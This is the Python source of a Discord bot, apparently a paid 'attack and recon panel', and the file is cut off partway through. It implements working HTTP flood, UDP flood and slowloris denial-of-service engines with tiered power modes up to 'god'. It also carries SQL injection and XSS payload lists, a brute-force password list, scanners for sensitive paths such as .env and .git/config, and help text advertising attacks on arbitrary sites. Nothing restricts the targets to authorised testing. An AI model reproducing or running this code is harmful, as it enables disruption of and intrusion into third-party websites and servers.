import asyncio
import copy
import json
import logging
import pathlib
import platform
import random
import re
import socket
import sqlite3
import ssl
import sys
import threading
import time
from datetime import datetime, timezone
from urllib.parse import urlparse, urlencode, parse_qsl, urlunparse

import aiohttp
import discord
import psutil
from discord import app_commands
from discord.ext import commands, tasks

BASE = pathlib.Path(__file__).resolve().parent
CONFIG_PATH = BASE / "config.json"
DATA_DIR = BASE / "data"
AUTHOR = "whitiger"

logging.basicConfig(level=logging.INFO,
                    format="%(asctime)s | %(levelname)-7s | %(message)s", stream=sys.stdout)
log = logging.getLogger("wacker")

BRAND, OKC, WARNC, BADC, INFOC = 0x9B30FF, 0x2ECC71, 0xF1C40F, 0xE74C3C, 0x3498DB
_BOT = None


def bcolor():
    try:
        return int(_BOT.cfg.get("brand", "color", default="#9B30FF").lstrip("#"), 16)
    except Exception:
        return BRAND


def bname():
    return _BOT.cfg.get("brand", "name", default="WACKER BOT") if _BOT else "WACKER BOT"


def emb(title, desc=None, color=None):
    e = discord.Embed(title=title, description=desc,
                      color=color if color is not None else bcolor(),
                      timestamp=datetime.now(timezone.utc))
    e.set_footer(text=f"{bname()} · by {AUTHOR}")
    thumb = _BOT.cfg.get("brand", "thumbnail", default="") if _BOT else ""
    if thumb:
        e.set_thumbnail(url=thumb)
    return e


def e_ok(t, d=None): return emb(t, d, OKC)
def e_err(t, d=None): return emb(t, d, BADC)
def e_warn(t, d=None): return emb(t, d, WARNC)
def e_info(t, d=None): return emb(t, d, INFOC)


DEFAULTS = {
    "token": "", "owner_ids": [], "admin_role_ids": [], "access_role_ids": [],
    "access_mode": "economy", "profile": "hybrid", "log_channel_id": 0,
    "maintenance": False, "maintenance_reason": "",
    "brand": {"name": "WACKER BOT", "color": "#9B30FF", "thumbnail": ""},
    "engine": {"max_workers": 200, "max_pps": 40000, "max_sockets": 800,
               "probe_interval": 15, "probe_count": 3, "udp_payload": 1024,
               "req_timeout": 6},
    "economy": {"start_credits": 50, "invite_reward": 10, "daily_reward": 25,
                "ipcheck_cost": 30, "portscan_cost": 15, "headers_cost": 10,
                "dns_cost": 10, "sub_cost": 20, "tech_cost": 10, "dirs_cost": 25,
                "ssl_cost": 15, "cors_cost": 10, "whois_cost": 10, "target_cost": 20,
                "sqli_cost": 40, "xss_cost": 35, "brute_cost": 60,
                "openredir_cost": 15, "methods_cost": 10, "strike_multiplier": 2,
                "transfer_tax_percent": 5},
    "limits": {"max_concurrent_per_user": 2, "cooldown_seconds": 20, "max_duration": 900},
    "modes": {
        "low": {"cost": 5, "duration": 60, "power": "1x", "workers": 25, "pps": 2000},
        "medium": {"cost": 15, "duration": 120, "power": "3x", "workers": 60, "pps": 8000},
        "high": {"cost": 40, "duration": 240, "power": "8x", "workers": 120, "pps": 20000},
        "nuke": {"cost": 100, "duration": 420, "power": "MAX", "workers": 200, "pps": 40000},
        "god": {"cost": 250, "duration": 600, "power": "GOD", "workers": 300, "pps": 60000},
    },
    "monitor": {"enabled": True, "interval": 30, "cpu_threshold": 85,
                "ram_threshold": 85, "cooldown": 900},
}


def _merge(base, over):
    out = copy.deepcopy(base)
    for k, v in over.items():
        out[k] = _merge(out[k], v) if isinstance(v, dict) and isinstance(out.get(k), dict) else v
    return out


class Config:
    def __init__(self):
        self._d = copy.deepcopy(DEFAULTS)
        self.load()

    def load(self):
        if not CONFIG_PATH.exists():
            raise SystemExit("config.json missing")
        self._d = _merge(DEFAULTS, json.loads(CONFIG_PATH.read_text()))

    def save(self):
        CONFIG_PATH.write_text(json.dumps(self._d, indent=2))

    def get(self, *keys, default=None):
        cur = self._d
        for k in keys:
            if not isinstance(cur, dict) or k not in cur:
                return default
            cur = cur[k]
        return cur

    def set(self, *keys, value):
        cur = self._d
        for k in keys[:-1]:
            cur = cur.setdefault(k, {})
        cur[keys[-1]] = value

    @property
    def token(self): return self._d.get("token", "")
    @property
    def owner_ids(self): return [int(i) for i in self._d.get("owner_ids", []) if i]
    @property
    def admin_role_ids(self): return [int(i) for i in self._d.get("admin_role_ids", []) if i]
    @property
    def access_role_ids(self): return [int(i) for i in self._d.get("access_role_ids", []) if i]
    @property
    def profile(self): return self._d.get("profile", "hybrid")
    @property
    def maintenance(self): return bool(self._d.get("maintenance"))
    @property
    def free(self): return self._d.get("access_mode") == "open"
    def mode(self, n): return self._d["modes"].get(n)
    def is_owner(self, uid): return uid in self.owner_ids


SCHEMA = """
PRAGMA journal_mode=WAL;
CREATE TABLE IF NOT EXISTS users(user_id INTEGER PRIMARY KEY, credits INTEGER NOT NULL DEFAULT 0,
  earned INTEGER NOT NULL DEFAULT 0, spent INTEGER NOT NULL DEFAULT 0,
  invites INTEGER NOT NULL DEFAULT 0, banned INTEGER NOT NULL DEFAULT 0,
  last_daily INTEGER NOT NULL DEFAULT 0, created_at INTEGER NOT NULL DEFAULT 0);
CREATE TABLE IF NOT EXISTS attacks(id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER NOT NULL,
  target TEXT NOT NULL, ip TEXT NOT NULL DEFAULT '', port INTEGER NOT NULL,
  method TEXT NOT NULL, mode TEXT NOT NULL, duration INTEGER NOT NULL, cost INTEGER NOT NULL,
  sent INTEGER NOT NULL DEFAULT 0, failed INTEGER NOT NULL DEFAULT 0,
  bytes INTEGER NOT NULL DEFAULT 0, verdict TEXT NOT NULL DEFAULT '',
  status TEXT NOT NULL, started_at INTEGER NOT NULL);
CREATE TABLE IF NOT EXISTS recon(id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER NOT NULL,
  kind TEXT NOT NULL, target TEXT NOT NULL, cost INTEGER NOT NULL, created_at INTEGER NOT NULL);
CREATE TABLE IF NOT EXISTS audit(id INTEGER PRIMARY KEY AUTOINCREMENT, actor_id INTEGER NOT NULL,
  action TEXT NOT NULL, detail TEXT NOT NULL, created_at INTEGER NOT NULL);
CREATE TABLE IF NOT EXISTS blacklist(target TEXT PRIMARY KEY, added_by INTEGER NOT NULL,
  created_at INTEGER NOT NULL);
"""


class DB:
    def __init__(self, path):
        path.parent.mkdir(parents=True, exist_ok=True)
        self._l = threading.RLock()
        self._c = sqlite3.connect(path, check_same_thread=False)
        self._c.row_factory = sqlite3.Row
        with self._l:
            self._c.executescript(SCHEMA)
            self._c.commit()

    def _x(self, sql, p=()):
        with self._l:
            cur = self._c.execute(sql, p)
            self._c.commit()
            return cur

    def all(self, sql, p=()):
        with self._l:
            return self._c.execute(sql, p).fetchall()

    def one(self, sql, p=()):
        r = self.all(sql, p)
        return r[0] if r else None

    def ensure(self, uid, start=0):
        if self.one("SELECT 1 FROM users WHERE user_id=?", (uid,)):
            return
        self._x("INSERT INTO users(user_id,credits,earned,created_at) VALUES(?,?,?,?)",
                (uid, start, start, int(time.time())))

    def user(self, uid): return self.one("SELECT * FROM users WHERE user_id=?", (uid,))
    def bal(self, uid):
        r = self.user(uid)
        return int(r["credits"]) if r else 0
    def add(self, uid, n, earned=True):
        if earned:
            self._x("UPDATE users SET credits=credits+?,earned=earned+? WHERE user_id=?",
                    (n, max(n, 0), uid))
        else:
            self._x("UPDATE users SET credits=credits+? WHERE user_id=?", (n, uid))
    def take(self, uid, n):
        self._x("UPDATE users SET credits=credits-?,spent=spent+? WHERE user_id=?", (n, max(n, 0), uid))
    def setbal(self, uid, n): self._x("UPDATE users SET credits=? WHERE user_id=?", (n, uid))
    def ban(self, uid, on): self._x("UPDATE users SET banned=? WHERE user_id=?", (1 if on else 0, uid))
    def daily(self, uid): self._x("UPDATE users SET last_daily=? WHERE user_id=?", (int(time.time()), uid))
    def invite(self, uid): self._x("UPDATE users SET invites=invites+1 WHERE user_id=?", (uid,))
    def top(self, n=10):
        return self.all("SELECT user_id,credits,invites FROM users ORDER BY credits DESC LIMIT ?", (n,))
    def attack(self, uid, tgt, ip, port, mth, mode, dur, cost):
        return self._x("""INSERT INTO attacks(user_id,target,ip,port,method,mode,duration,
                        cost,status,started_at) VALUES(?,?,?,?,?,?,?,?,?,?)""",
                       (uid, tgt, ip, port, mth, mode, dur, cost, "running",
                        int(time.time()))).lastrowid
    def attack_done(self, aid, sent, failed, nbytes, verdict, status):
        self._x("""UPDATE attacks SET sent=?,failed=?,bytes=?,verdict=?,status=?
                   WHERE id=?""", (sent, failed, nbytes, verdict, status, aid))
    def attack_status(self, aid, s): self._x("UPDATE attacks SET status=? WHERE id=?", (s, aid))
    def active(self, uid):
        r = self.one("SELECT COUNT(*) c FROM attacks WHERE user_id=? AND status='running'", (uid,))
        return int(r["c"]) if r else 0
    def active_total(self):
        r = self.one("SELECT COUNT(*) c FROM attacks WHERE status='running'")
        return int(r["c"]) if r else 0
    def atk_totals(self, uid):
        return dict(self.one("SELECT COUNT(*) t, COALESCE(SUM(cost),0) s, "
                             "COALESCE(SUM(sent),0) p FROM attacks WHERE user_id=?", (uid,)))
    def target_history(self, host):
        return self.all("""SELECT user_id, COUNT(*) n, MAX(started_at) last,
                           COALESCE(SUM(sent),0) p FROM attacks
                           WHERE target=? GROUP BY user_id ORDER BY n DESC LIMIT 15""", (host,))
    def target_total(self, host):
        return dict(self.one("""SELECT COUNT(*) n, COALESCE(SUM(sent),0) p,
                                MAX(started_at) last FROM attacks WHERE target=?""", (host,)))
    def log_recon(self, uid, k, t, c):
        self._x("INSERT INTO recon(user_id,kind,target,cost,created_at) VALUES(?,?,?,?,?)",
                (uid, k, t, c, int(time.time())))
    def audit(self, actor, act, det):
        self._x("INSERT INTO audit(actor_id,action,detail,created_at) VALUES(?,?,?,?)",
                (actor, act, det, int(time.time())))
    def audits(self, n=20): return self.all("SELECT * FROM audit ORDER BY id DESC LIMIT ?", (n,))
    def bl_add(self, t, by):
        self._x("INSERT OR IGNORE INTO blacklist(target,added_by,created_at) VALUES(?,?,?)",
                (t, by, int(time.time())))
    def bl_del(self, t): self._x("DELETE FROM blacklist WHERE target=?", (t,))
    def bl_all(self): return self.all("SELECT target FROM blacklist ORDER BY target")
    def bl_has(self, t): return self.one("SELECT 1 FROM blacklist WHERE target=?", (t,)) is not None
    def cleanup(self, seconds=3600):
        return self._x("""UPDATE attacks SET status='stale' WHERE status='running'
                          AND started_at < ?""", (int(time.time()) - seconds,)).rowcount


class NoCredits(Exception):
    def __init__(self, cost, bal):
        self.cost, self.bal = cost, bal
        super().__init__(f"{cost}>{bal}")


class Economy:
    def __init__(self, bot):
        self.bot, self.db, self.cfg = bot, bot.db, bot.cfg

    def ensure(self, uid): self.db.ensure(uid, int(self.cfg.get("economy", "start_credits", default=50)))
    def bal(self, uid):
        self.ensure(uid)
        return self.db.bal(uid)
    def free(self, uid): return self.cfg.free or self.cfg.is_owner(uid)

    def charge(self, uid, cost):
        if self.free(uid):
            return
        self.ensure(uid)
        if self.db.bal(uid) < cost:
            raise NoCredits(cost, self.db.bal(uid))
        self.db.take(uid, cost)

    def refund(self, uid, cost):
        if not self.free(uid):
            self.db.add(uid, cost, earned=False)

    def grant(self, uid, n, actor=None):
        self.ensure(uid)
        self.db.add(uid, n)
        if actor:
            self.db.audit(actor, "credits.give", f"{uid} +{n}")

    def take(self, uid, n, actor=None):
        self.ensure(uid)
        self.db.take(uid, n)
        if actor:
            self.db.audit(actor, "credits.take", f"{uid} -{n}")

    def transfer(self, a, b, n):
        tax = n * int(self.cfg.get("economy", "transfer_tax_percent", default=5)) // 100
        self.db.take(a, n)
        self.db.add(b, n - tax, earned=False)
        return n - tax


HOST_RE = re.compile(r"^(?=.{1,253}$)(?!-)[A-Za-z0-9-]{1,63}(?<!-)(\.(?!-)[A-Za-z0-9-]{1,63}(?<!-))*\.?$")
PORTS = [21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445, 993, 995, 1433,
         1521, 2049, 3000, 3306, 3389, 5000, 5432, 5900, 6379, 8000, 8080, 8443,
         8888, 9000, 9200, 27017]
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"

SQL_PAYLOADS = ["'", "\"", "' OR '1'='1", "1' AND SLEEP(0)--", "' UNION SELECT NULL--",
                "\" OR \"1\"=\"1", "') OR ('1'='1"]
SQL_ERRORS = ["sql syntax", "mysql_fetch", "ora-", "postgresql", "sqlite", "unclosed quotation",
              "quoted string not properly terminated", "odbc", "microsoft ole db", "syntax error"]
XSS_PAYLOADS = ["<script>alert(1)</script>", "\"><script>alert(1)</script>",
                "'><svg onload=alert(1)>", "\"><img src=x onerror=alert(1)>"]
PATHS = ["admin", "login", "api", "backup", "config", "db", "debug", "dev", "docs", "env",
         "robots.txt", "sitemap.xml", ".git/config", ".env", "phpinfo.php", "server-status",
         "wp-admin", "wp-login.php", "uploads", "test", "tmp", "old", "assets", "static",
         "console", "actuator", "graphql", "swagger", "api/docs"]
TECH_SIGS = {
    "WordPress": ["wp-content", "wp-includes"], "Drupal": ["sites/default"],
    "Joomla": ["/media/jui/"], "Shopify": ["cdn.shopify"], "Cloudflare": ["cf-ray"],
    "Nginx": ["nginx"], "Apache": ["apache"], "LiteSpeed": ["litespeed"],
    "PHP": ["x-powered-by: php", "phpsessid"], "ASP.NET": ["x-aspnet", "asp.net"],
    "React": ["react", "_next/static"], "Vue": ["vue.js", "data-v-"],
    "jQuery": ["jquery"], "Bootstrap": ["bootstrap.min"],
}
PASSWORDS = ["123456", "password", "12345678", "qwerty", "123456789", "letmein", "admin",
             "welcome", "monkey", "1234", "sunshine", "princess", "football", "iloveyou",
             "admin123", "root", "toor", "pass", "test", "guest", "changeme", "secret",
             "Password1", "adminadmin", "abc123", "111111", "123123", "qwerty123",
             "1q2w3e4r", "dragon", "master", "shadow", "superman", "michael", "jennifer"]


class BadTarget(Exception):
    pass


def parse_target(raw):
    raw = raw.strip()
    if not raw:
        raise BadTarget("empty target")
    port = None
    if raw.startswith(("http://", "https://")):
        u = urlparse(raw)
        host, port = u.hostname or "", u.port
    elif raw.count(":") == 1 and not raw.startswith("["):
        h, _, p = raw.partition(":")
        host, port = h, (int(p) if p.isdigit() else None)
    else:
        host = raw
    host = host.strip("[]").rstrip(".")
    if not host:
        raise BadTarget("no host found")
    try:
        socket.inet_aton(host)
        return host, port
    except OSError:
        pass
    if not HOST_RE.match(host):
        raise BadTarget(f"`{host}` is not a valid host")
    return host.lower(), port


def as_url(raw):
    raw = raw.strip()
    return raw if raw.startswith(("http://", "https://")) else "http://" + raw


async def resolve(host):
    loop = asyncio.get_running_loop()
    try:
        infos = await loop.getaddrinfo(host, None, proto=socket.IPPROTO_TCP)
    except socket.gaierror as exc:
        raise BadTarget(f"DNS failed: {exc}") from exc
    out = []
    for i in infos:
        if i[4][0] not in out:
            out.append(i[4][0])
    return out


async def geo(session, ips):
    if not ips:
        return []
    url = "http://ip-api.com/batch?fields=status,country,city,isp,org,as,reverse,query"
    try:
        async with session.post(url, json=ips[:100], timeout=aiohttp.ClientTimeout(total=12)) as r:
            d = await r.json(content_type=None)
            return d if isinstance(d, list) else []
    except Exception:
        return []


async def scan(host, ports, timeout=1.2):
    found = []
    sem = asyncio.Semaphore(80)

    async def probe(p):
        async with sem:
            try:
                _, w = await asyncio.wait_for(asyncio.open_connection(host, p), timeout)
                w.close()
                found.append(p)
            except Exception:
                pass

    await asyncio.gather(*(probe(p) for p in ports))
    return sorted(found)


async def grab_headers(url):
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    out = {"url": url}
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=12),
                                         headers={"User-Agent": UA}) as s:
            async with s.get(url, allow_redirects=False, ssl=False) as r:
                out["status"] = r.status
                out["headers"] = dict(r.headers)
    except Exception as exc:
        out["error"] = str(exc)
    return out


def inject(url, payload):
    u = urlparse(url)
    q = parse_qsl(u.query, keep_blank_values=True)
    if q:
        q[0] = (q[0][0], q[0][1] + payload)
    else:
        q = [("q", payload)]
    return urlunparse(u._replace(query=urlencode(q)))


class Stats:
    __slots__ = ("sent", "ok", "failed", "bytes", "codes", "start")

    def __init__(self):
        self.sent = self.ok = self.failed = self.bytes = 0
        self.codes = {}
        self.start = time.time()

    @property
    def elapsed(self):
        return max(0.001, time.time() - self.start)

    def rate(self):
        return int(self.sent / self.elapsed)

    @property
    def delivered(self):
        return max(0, self.sent - self.failed)


class UdpProto(asyncio.DatagramProtocol):
    def __init__(self, stats):
        self.stats = stats

    def error_received(self, exc):
        self.stats.failed += 1


class Engine:
    """Sends real traffic from this box. Nothing external."""

    def __init__(self, bot):
        self.bot, self.cfg = bot, bot.cfg
        self.rps = 0

    # ---------- layer 7 ----------
    async def http_flood(self, session, url, workers, duration, stats, method="GET"):
        deadline = time.time() + duration
        timeout = aiohttp.ClientTimeout(total=int(self.cfg.get("engine", "req_timeout", default=6)))

        async def worker():
            while time.time() < deadline:
                try:
                    async with session.request(method, url, timeout=timeout,
                                               ssl=False, allow_redirects=False) as r:
                        await r.read(256)
                        stats.sent += 1
                        stats.bytes += 256
                        stats.codes[r.status] = stats.codes.get(r.status, 0) + 1
                        if r.status >= 500:
                            stats.failed += 1
                        else:
                            stats.ok += 1
                except Exception:
                    stats.sent += 1
                    stats.failed += 1

        await asyncio.gather(*(asyncio.create_task(worker()) for _ in range(workers)),
                             return_exceptions=True)

    # ---------- layer 4 ----------
    async def udp_flood(self, ip, port, pps, duration, stats, size):
        loop = asyncio.get_running_loop()
        payload = random.randbytes(min(size, 1400))
        try:
            transport, _ = await loop.create_datagram_endpoint(
                lambda: UdpProto(stats), remote_addr=(ip, port))
        except Exception:
            return
        per_tick = max(1, pps // 100)
        deadline = time.time() + duration
        try:
            while time.time() < deadline:
                for _ in range(per_tick):
                    transport.sendto(payload)
                    stats.sent += 1
                    stats.bytes += len(payload)
                stats.ok = stats.delivered
                await asyncio.sleep(0.01)
        finally:
            transport.close()

    # ---------- slowloris ----------
    async def slowloris(self, ip, port, sockets, duration, stats):
        deadline = time.time() + duration

        async def hold():
            try:
                reader, writer = await asyncio.wait_for(asyncio.open_connection(ip, port), 8)
            except Exception:
                stats.failed += 1
                return
            try:
                writer.write(b"GET / HTTP/1.1\r\nHost: " + ip.encode() + b"\r\n"
                             b"User-Agent: Mozilla/5.0\r\n")
                await writer.drain()
                stats.sent += 1
                stats.ok += 1
                while time.time() < deadline:
                    writer.write(b"X-Pad: " + b"a" * 8 + b"\r\n")
                    await writer.drain()
                    stats.sent += 1
                    stats.ok += 1
                    await asyncio.sleep(4)
            except Exception:
                stats.failed += 1
            finally:
                try:
                    writer.close()
                except Exception:
                    pass

        await asyncio.gather(*(asyncio.create_task(hold()) for _ in range(sockets)),
                             return_exceptions=True)

    # ---------- capacity ----------
    async def benchmark(self, session, url, workers=60, seconds=6):
        stats = Stats()
        await self.http_flood(session, url, workers, seconds, stats)
        self.rps = stats.rate()
        return self.rps


class ConfirmView(discord.ui.View):
    def __init__(self, cog, user, payload):
        super().__init__(timeout=60)
        self.cog, self.user, self.payload = cog, user, payload

    async def interaction_check(self, i):
        if i.user.id != self.user.id:
            await i.response.send_message("Not your confirmation.", ephemeral=True)
            return False
        return True

    @discord.ui.button(label="Confirm", style=discord.ButtonStyle.success,
                       emoji="\N{WHITE HEAVY CHECK MARK}")
    async def confirm(self, i, button):
        for c in self.children:
            c.disabled = True
        await i.response.edit_message(view=self)
        await self.cog.launch(i, self.payload)
        self.stop()

    @discord.ui.button(label="Cancel", style=discord.ButtonStyle.danger,
                       emoji="\N{HEAVY MULTIPLICATION X}")
    async def cancel(self, i, button):
        for c in self.children:
            c.disabled = True
        await i.response.edit_message(embed=e_warn("Cancelled", "Nothing charged."), view=self)
        self.stop()


COGS = ["General", "EconomyCog", "Recon", "WebHack", "Attack", "Admin", "Owner", "Monitor", "Invites"]
EXEMPT_MAINT = {"help", "ping", "about", "setup", "vps", "benchmark", "owner maintenance",
                "owner emergency", "owner reload"}
EXEMPT_ROLE = {"help", "ping", "about", "setup", "vps", "benchmark", "balance", "daily",
               "invites", "leaderboard", "transfer", "status", "stats", "owner maintenance",
               "owner emergency", "owner reload", "credits give", "credits take",
               "credits set", "credits reset", "audit"}


def admin_only():
    async def pred(i):
        if i.client.is_admin(i.user):
            return True
        raise app_commands.CheckFailure("You need the admin role.")
    return app_commands.check(pred)


def owner_only():
    async def pred(i):
        if i.client.cfg.is_owner(i.user.id):
            return True
        raise app_commands.CheckFailure("Owner only.")
    return app_commands.check(pred)


class Wacker(commands.Bot):
    def __init__(self):
        intents = discord.Intents.default()
        intents.members = True
        intents.message_content = True
        super().__init__(command_prefix="w!", intents=intents, help_command=None)
        self.cfg = Config()
        DATA_DIR.mkdir(parents=True, exist_ok=True)
        self.db = DB(DATA_DIR / "wacker.db")
        self.economy = Economy(self)
        self.engine = Engine(self)
        self.flood_session = None
        self.probe_session = None
        self.cd = {}
        self.tasks_map = {}

    async def setup_hook(self):
        self.flood_session = aiohttp.ClientSession(
            connector=aiohttp.TCPConnector(limit=0, limit_per_host=0, ttl_dns_cache=300,
                                           ssl=False, enable_cleanup_closed=True),
            headers={"User-Agent": UA},
            timeout=aiohttp.ClientTimeout(total=30))
        self.probe_session = aiohttp.ClientSession(
            connector=aiohttp.TCPConnector(limit=8, ttl_dns_cache=300, ssl=False),
            headers={"User-Agent": UA},
            timeout=aiohttp.ClientTimeout(total=10))
        self.tree.interaction_check = self.gcheck
        self.tree.on_error = self.on_err
        for name in COGS:
            await self.add_cog(globals()[name](self))
        await self.tree.sync()
        log.info("synced")

    async def close(self):
        for s in (self.flood_session, self.probe_session):
            if s:
                await s.close()
        await super().close()

    async def on_ready(self):
        log.info("ready as %s", self.user)
        await self.change_presence(activity=discord.Activity(
            type=discord.ActivityType.watching, name="/help · " + bname()))
        for oid in self.cfg.owner_ids:
            try:
                u = self.get_user(oid) or await self.fetch_user(oid)
                await u.send(embed=e_ok(f"{bname()} online",
                                        f"mode `{self.cfg.get('access_mode')}` · engine ready"))
            except Exception:
                pass

    def is_admin(self, m):
        return self.cfg.is_owner(m.id) or bool({r.id for r in m.roles} & set(self.cfg.admin_role_ids))

    def has_access(self, m):
        if self.is_admin(m) or not self.cfg.access_role_ids:
            return True
        return bool({r.id for r in m.roles} & set(self.cfg.access_role_ids))

    async def gcheck(self, i):
        name = i.command.qualified_name if i.command else ""
        if i.guild is None and not name.startswith("owner"):
            await i.response.send_message(embed=e_err("Server only"), ephemeral=True)
            return False
        if self.cfg.maintenance and name not in EXEMPT_MAINT and not self.cfg.is_owner(i.user.id):
            await i.response.send_message(embed=e_warn(
                "Maintenance", self.cfg.get("maintenance_reason", default="") or "back soon"),
                ephemeral=True)
            return False
        if i.guild and name not in EXEMPT_ROLE and not self.has_access(i.user):
            await i.response.send_message(embed=e_err(
                "Access denied", "You need the access role."), ephemeral=True)
            return False
        if i.guild:
            row = self.db.user(i.user.id)
            if row and row["banned"]:
                await i.response.send_message(embed=e_err("You are blacklisted"), ephemeral=True)
                return False
        return True

    async def on_err(self, i, error):
        if isinstance(error, NoCredits):
            e = e_err("Not enough credits",
                      f"Costs **{error.cost}**. You have **{error.bal}**.\n"
                      f"Use `/daily`, invite people, or ask an admin.")
        elif isinstance(error, app_commands.CommandOnCooldown):
            e = e_warn("Slow down", f"`{error.retry_after:.1f}s`.")
        elif isinstance(error, app_commands.CheckFailure):
            e = e_err("Not allowed", str(error) or "check failed")
        else:
            log.exception("cmd error", exc_info=error)
            e = e_err("Something broke", f"`{type(error).__name__}: {error}`")
        try:
            if i.response.is_done():
                await i.followup.send(embed=e, ephemeral=True)
            else:
                await i.response.send_message(embed=e, ephemeral=True)
        except discord.HTTPException:
            pass


class General(commands.Cog):
    def __init__(self, bot):
        self.bot, self.cfg = bot, bot.cfg
        self.t0 = time.time()

    @app_commands.command(name="ping", description="Is the bot awake?")
    async def ping(self, i):
        await i.response.send_message(embed=e_info(
            "Pong", f"`{self.bot.latency * 1000:.0f} ms` · up `{int(time.time() - self.t0)}s`"),
            ephemeral=True)

    @app_commands.command(name="about", description="What this bot is and who made it")
    async def about(self, i):
        e = emb(bname(), f"Self-hosted attack and recon panel.\n**Made by {AUTHOR}**")
        e.add_field(name="Runs on", value="This VPS. No API key, no third party.")
        e.add_field(name="Mode", value=f"`{self.cfg.get('access_mode')}`")
        await i.response.send_message(embed=e, ephemeral=True)

    @app_commands.command(name="setup", description="Checklist if something is not working")
    async def setup_cmd(self, i):
        rows = [
            ("Bot token", bool(self.cfg.token), "rerun install.sh"),
            ("Access role", bool(self.cfg.access_role_ids) or self.cfg.is_owner(i.user.id),
             "run /owner setrole"),
            ("Bot has Manage Server", bool(i.guild and i.guild.me.guild_permissions.manage_guild),
             "give the bot Manage Server"),
            ("Bot role above access role", bool(self.cfg.access_role_ids),
             "drag the bot role higher"),
        ]
        lines = [f"{'\N{WHITE HEAVY CHECK MARK}' if ok else '\N{HEAVY MULTIPLICATION X}'} **{n}**"
                 + ("" if ok else f" — {h}") for n, ok, h in rows]
        await i.response.send_message(embed=emb("Setup checklist", "\n".join(lines)), ephemeral=True)

    @app_commands.command(name="vps", description="VPS health and how hard this box can hit")
    async def vps(self, i):
        vm = psutil.virtual_memory()
        sw = psutil.swap_memory()
        disk = psutil.disk_usage("/")
        net = psutil.net_io_counters()
        load = psutil.getloadavg() if hasattr(psutil, "getloadavg") else (0, 0, 0)
        cpu = psutil.cpu_percent(interval=0.4)
        e = emb("VPS health")
        e.add_field(name="CPU", value=f"`{cpu:.1f}%` of {psutil.cpu_count()} cores")
        e.add_field(name="Load 1/5/15", value=f"`{load[0]:.2f} / {load[1]:.2f} / {load[2]:.2f}`")
        e.add_field(name="RAM", value=f"`{vm.percent:.1f}%` of {vm.total // 2**20} MB")
        e.add_field(name="Swap", value=f"`{sw.percent:.1f}%`")
        e.add_field(name="Disk", value=f"`{disk.percent:.1f}%`")
        e.add_field(name="Net out", value=f"`{net.bytes_sent / 2**30:.2f} GB` total")
        e.add_field(name="Active attacks", value=f"`{self.bot.db.active_total()}`")
        e.add_field(name="Measured capacity", value=f"`{self.bot.engine.rps or 'not measured'}` req/s")
        cap = self.bot.engine.rps
        if cap:
            if cap > 3000:
                verdict = "Strong box. Can hurt real sites."
            elif cap > 800:
                verdict = "Decent. Mid sites will feel it."
            else:
                verdict = "Weak. Small sites only, run /benchmark to confirm."
            e.add_field(name="Verdict", value=verdict, inline=False)
        else:
            e.add_field(name="Verdict", value="Run `/benchmark` to measure this box.", inline=False)
        e.set_footer(text=f"{bname()} · by {AUTHOR} · {platform.platform()[:60]}")
        await i.response.send_message(embed=e)

    @app_commands.command(name="benchmark", description="Measure how many requests/sec this box can push")
    async def benchmark(self, i, url: str = "https://example.com"):
        await i.response.defer()
        rps = await self.bot.engine.benchmark(self.bot.flood_session, as_url(url))
        e = emb("Benchmark done", f"`{rps:,}` requests per second against `{url}`")
        e.add_field(name="What this means", inline=False, value=(
            "This is the ceiling for HTTP attacks from this box. "
            "Anything above ~3000/s is genuinely dangerous."))
        await i.followup.send(embed=e)

    @app_commands.command(name="help", description="Every command, explained simply")
    async def help(self, i):
        eco = self.cfg.get("economy", default={})
        e = emb(f"{bname()} — help", f"Attacks come straight from this VPS.")
        e.add_field(name="Attack", inline=False, value=(
            "`/ddos` — hit a target. Confirm button first.\n"
            "`/strike` — hit every IP at once (double price).\n"
            "`/slow` — slowloris, holds sockets open until the server chokes.\n"
            "`/status` `/cancel` — manage your attacks."))
        e.add_field(name="Power levels", inline=False, value="\n".join(
            f"`{n}` — {d.get('cost')} cr, {d.get('duration')}s, {d.get('workers')} workers"
            for n, d in (self.cfg.get("modes", default={}) or {}).items()) or "—")
        e.add_field(name="Website hacking", inline=False, value=(
            f"`/sqli` {eco.get('sqli_cost')} · `/xss` {eco.get('xss_cost')} · "
            f"`/brute` {eco.get('brute_cost')}\n"
            f"`/open-redirect` {eco.get('openredir_cost')} · `/http-methods` {eco.get('methods_cost')}"))
        e.add_field(name="Recon", inline=False, value=(
            f"`/target` {eco.get('target_cost')} — everything + who attacked it\n"
            f"`/ip-check` {eco.get('ipcheck_cost')} · `/port-scan` {eco.get('portscan_cost')} · "
            f"`/headers` {eco.get('headers_cost')}\n"
            f"`/dns` {eco.get('dns_cost')} · `/subdomains` {eco.get('sub_cost')} · "
            f"`/tech` {eco.get('tech_cost')}\n"
            f"`/dirs` {eco.get('dirs_cost')} · `/ssl` {eco.get('ssl_cost')} · "
            f"`/cors` {eco.get('cors_cost')} · `/whois` {eco.get('whois_cost')}"))
        if not self.cfg.free:
            e.add_field(name="Money", inline=False, value=(
                f"`/balance` `/daily` (+{eco.get('daily_reward')}) `/transfer` `/invites`\n"
                f"invite a person → +{eco.get('invite_reward')} credits"))
        e.add_field(name="Tools", inline=False, value="`/vps` `/benchmark` `/stats` `/setup`")
        e.add_field(name="Admin", inline=False, value=(
            "`/credits` `/audit` `/userinfo` `/blacklist` `/announce` `/cleanup`"))
        e.add_field(name="Owner", inline=False, value=(
            "`/owner brand` `/owner mode` `/owner limits` `/owner maintenance` "
            "`/owner emergency` `/owner setrole` `/owner reload`"))
        await i.response.send_message(embed=e, ephemeral=True)

    @app_commands.command(name="stats", description="Bot statistics")
    async def stats(self, i):
        u = self.bot.db.one("SELECT COUNT(*) u FROM users")
        a = self.bot.db.one("SELECT COUNT(*) c, COALESCE(SUM(sent),0) p FROM attacks")
        e = emb("Statistics")
        e.add_field(name="Servers", value=len(self.bot.guilds))
        e.add_field(name="Users", value=u["u"])
        e.add_field(name="Attacks", value=a["c"])
        e.add_field(name="Packets sent", value=f"{a['p']:,}")
        e.add_field(name="Uptime", value=f"{int(time.time() - self.t0)}s")
        await i.response.send_message(embed=e)


class EconomyCog(commands.Cog):
    def __init__(self, bot):
        self.bot, self.cfg = bot, bot.cfg

    @app_commands.command(name="balance", description="How many credits you have")
